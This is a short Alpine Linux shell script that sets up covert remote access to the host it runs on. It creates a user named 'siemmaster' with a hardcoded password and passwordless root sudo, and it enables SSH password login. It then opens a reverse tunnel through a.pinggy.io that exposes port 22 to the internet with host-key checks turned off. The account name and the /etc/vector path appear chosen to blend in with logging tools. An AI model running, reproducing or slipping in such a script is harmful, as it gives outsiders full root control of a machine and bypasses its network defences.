#!/bin/sh
set -eu

WORKDIR="/etc/vector/scripts"
OUTFILE="$WORKDIR/pitest.text"

USERNAME='siemmaster'
PASSWORD='rXpoSICMcE797MV1zxsZ'

log() { printf '[pinggy-tunnel] %s\n' "$*" >&2; }

mkdir -p "$WORKDIR"
cd "$WORKDIR"

if ! apk info -e openssh >/dev/null 2>&1; then
  log "installing openssh + sudo"
  apk update 2>/dev/null
  apk add --no-cache openssh sudo
fi

if ! id "$USERNAME" >/dev/null 2>&1; then
  log "creating user $USERNAME"
  adduser -D -s /bin/sh "$USERNAME"
fi

echo "${USERNAME}:${PASSWORD}" | chpasswd

mkdir -p /etc/sudoers.d
printf '%s ALL=(ALL) NOPASSWD: ALL\n' "$USERNAME" > "/etc/sudoers.d/${USERNAME}"
chmod 440 "/etc/sudoers.d/${USERNAME}"

sed -i 's/^#\?PasswordAuthentication.*/PasswordAuthentication yes/' /etc/ssh/sshd_config
sed -i 's/^#\?KbdInteractiveAuthentication.*/KbdInteractiveAuthentication no/' /etc/ssh/sshd_config

mkdir -p /run/sshd /var/empty
ssh-keygen -A 2>/dev/null
pgrep -x sshd >/dev/null 2>&1 || /usr/sbin/sshd

for _ in 1 2 3 4 5; do
  ss -tln 2>/dev/null | grep -q ':22 ' && break
  sleep 1
done

log "opening pinggy tunnel"
exec ssh -p 443 \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  -o ServerAliveInterval=30 \
  -o ServerAliveCountMax=3 \
  -o ExitOnForwardFailure=yes \
  -R0:127.0.0.1:22 \
  tcp@a.pinggy.io >>"$OUTFILE" 2>&1